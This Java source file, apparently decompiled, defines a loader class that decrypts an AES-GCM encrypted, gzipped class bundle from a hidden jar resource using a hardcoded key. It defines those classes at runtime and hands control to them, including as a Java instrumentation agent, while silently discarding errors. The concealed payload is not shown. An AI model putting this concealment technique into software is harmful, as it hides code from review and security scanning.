import java.io.ByteArrayInputStream;
import java.io.ByteArrayOutputStream;
import java.io.InputStream;
import java.lang.instrument.Instrumentation;
import java.lang.invoke.MethodHandles;
import java.lang.reflect.Method;
import java.nio.ByteBuffer;
import java.nio.charset.StandardCharsets;
import java.security.GeneralSecurityException;
import java.security.Key;
import java.util.ArrayList;
import java.util.HashSet;
import java.util.List;
import java.util.zip.GZIPInputStream;
import javax.crypto.Cipher;
import javax.crypto.spec.GCMParameterSpec;
import javax.crypto.spec.SecretKeySpec;

public final class VaultBoot {
    private static final String PAYLOAD_RES = "/META-INF/m/r.bin";
    private static final byte[] VK = new byte[]{-59, 79, 35, 54, -87, 86, 73, -5, -34, -123, 51, 77, 29, 35, -34, -18, 127, -55, 97, -53, 11, -33, -54, 92, 1, -104, -26, -76, -120, -115, 45, 59};
    private static volatile boolean loaded;
    private static volatile String entryBinaryName;

    private VaultBoot() {
    }

    public static void boot(String string) {
        try {
            VaultBoot.ensureLoaded();
            Class<?> clazz = Class.forName(entryBinaryName, true, VaultBoot.class.getClassLoader());
            Method method = clazz.getDeclaredMethod("startLauncherBootstrap", String.class);
            method.setAccessible(true);
            method.invoke(null, string);
        }
        catch (Throwable throwable) {

        }
    }

    public static void main(String[] stringArray) throws Exception {
        VaultBoot.ensureLoaded();
        Class<?> clazz = Class.forName(entryBinaryName, true, VaultBoot.class.getClassLoader());
        Method method = clazz.getDeclaredMethod("main", String[].class);
        method.invoke(null, new Object[]{stringArray});
    }

    public static void premain(String string, Instrumentation instrumentation) throws Exception {
        VaultBoot.ensureLoaded();
        Class<?> clazz = Class.forName(entryBinaryName, true, VaultBoot.class.getClassLoader());
        Method method = clazz.getDeclaredMethod("premain", String.class, Instrumentation.class);
        method.invoke(null, string, instrumentation);
    }

    public static void agentmain(String string, Instrumentation instrumentation) throws Exception {
        VaultBoot.ensureLoaded();
        Class<?> clazz = Class.forName(entryBinaryName, true, VaultBoot.class.getClassLoader());
        Method method = clazz.getDeclaredMethod("agentmain", String.class, Instrumentation.class);
        method.invoke(null, string, instrumentation);
    }

    private static synchronized void ensureLoaded() throws Exception {
        if (loaded) {
            return;
        }
        byte[] byArray = VaultBoot.decryptPayload(VaultBoot.readAll(VaultBoot.class.getResourceAsStream(PAYLOAD_RES)), VK);
        ByteBuffer byteBuffer = ByteBuffer.wrap(byArray);
        entryBinaryName = VaultBoot.readUtf(byteBuffer);
        ClassLoader classLoader = VaultBoot.class.getClassLoader();
        HashSet<Object> hashSet = new HashSet<Object>();
        ArrayList<byte[]> arrayList = new ArrayList<byte[]>();
        while (byteBuffer.hasRemaining()) {
            String string = VaultBoot.readUtf(byteBuffer);
            int n = byteBuffer.getInt();
            byte[] byArray2 = new byte[n];
            byteBuffer.get(byArray2);
            hashSet.add(string);
            arrayList.add(byArray2);
        }
        VaultBoot.defineAllClasses(arrayList);
        for (String string : hashSet) {
            Class.forName(string, false, classLoader);
        }
        loaded = true;
    }

    private static void defineAllClasses(List<byte[]> list) throws Exception {
        ArrayList<byte[]> arrayList = new ArrayList<byte[]>(list);
        for (int i = 0; i < arrayList.size() + 16 && !arrayList.isEmpty(); ++i) {
            ArrayList<byte[]> arrayList2 = new ArrayList<byte[]>();
            for (byte[] byArray : arrayList) {
                if (VaultBoot.tryDefineClass(byArray)) continue;
                arrayList2.add(byArray);
            }
            if (arrayList2.isEmpty()) {
                return;
            }
            if (arrayList2.size() == arrayList.size()) {
                throw new IllegalStateException("vault define failed, " + arrayList2.size() + " left");
            }
            arrayList = arrayList2;
        }
    }

    private static boolean tryDefineClass(byte[] byArray) {
        try {
            MethodHandles.Lookup lookup = MethodHandles.privateLookupIn(VaultBoot.class, (MethodHandles.Lookup)MethodHandles.lookup());
            lookup.defineClass(byArray);
            return true;
        }
        catch (LinkageError linkageError) {
            String string = linkageError.getMessage();
            return string != null && (string.contains("duplicate class definition") || string.contains("attempted duplicate"));
        }
        catch (Throwable throwable) {
            return false;
        }
    }

    private static byte[] decryptPayload(byte[] byArray, byte[] byArray2) throws GeneralSecurityException {
        if (byArray == null || byArray.length < 28 || byArray2.length != 32) {
            throw new GeneralSecurityException("vault");
        }
        byte[] byArray3 = new byte[12];
        System.arraycopy(byArray, 0, byArray3, 0, 12);
        byte[] byArray4 = new byte[byArray.length - 12];
        System.arraycopy(byArray, 12, byArray4, 0, byArray4.length);
        Cipher cipher = Cipher.getInstance("AES/GCM/NoPadding");
        cipher.init(2, (Key)new SecretKeySpec(byArray2, "AES"), new GCMParameterSpec(128, byArray3));
        byte[] byArray5 = cipher.doFinal(byArray4);
        try (GZIPInputStream gZIPInputStream = new GZIPInputStream(new ByteArrayInputStream(byArray5));){
            byte[] byArray6;
            try (ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();){
                int n;
                byte[] byArray7 = new byte[8192];
                while ((n = gZIPInputStream.read(byArray7)) >= 0) {
                    byteArrayOutputStream.write(byArray7, 0, n);
                }
                byArray6 = byteArrayOutputStream.toByteArray();
            }
            return byArray6;
        }
        catch (Exception exception) {
            throw new GeneralSecurityException(exception);
        }
    }

    private static String readUtf(ByteBuffer byteBuffer) {
        int n = byteBuffer.getShort() & 0xFFFF;
        byte[] byArray = new byte[n];
        byteBuffer.get(byArray);
        return new String(byArray, StandardCharsets.UTF_8);
    }

    private static byte[] readAll(InputStream inputStream) throws Exception {
        if (inputStream == null) {
            throw new IllegalStateException("payload missing");
        }
        try (InputStream inputStream2 = inputStream;){
            byte[] byArray;
            try (ByteArrayOutputStream byteArrayOutputStream = new ByteArrayOutputStream();){
                int n;
                byte[] byArray2 = new byte[16384];
                while ((n = inputStream2.read(byArray2)) >= 0) {
                    byteArrayOutputStream.write(byArray2, 0, n);
                }
                byArray = byteArrayOutputStream.toByteArray();
            }
            return byArray;
        }
    }
}
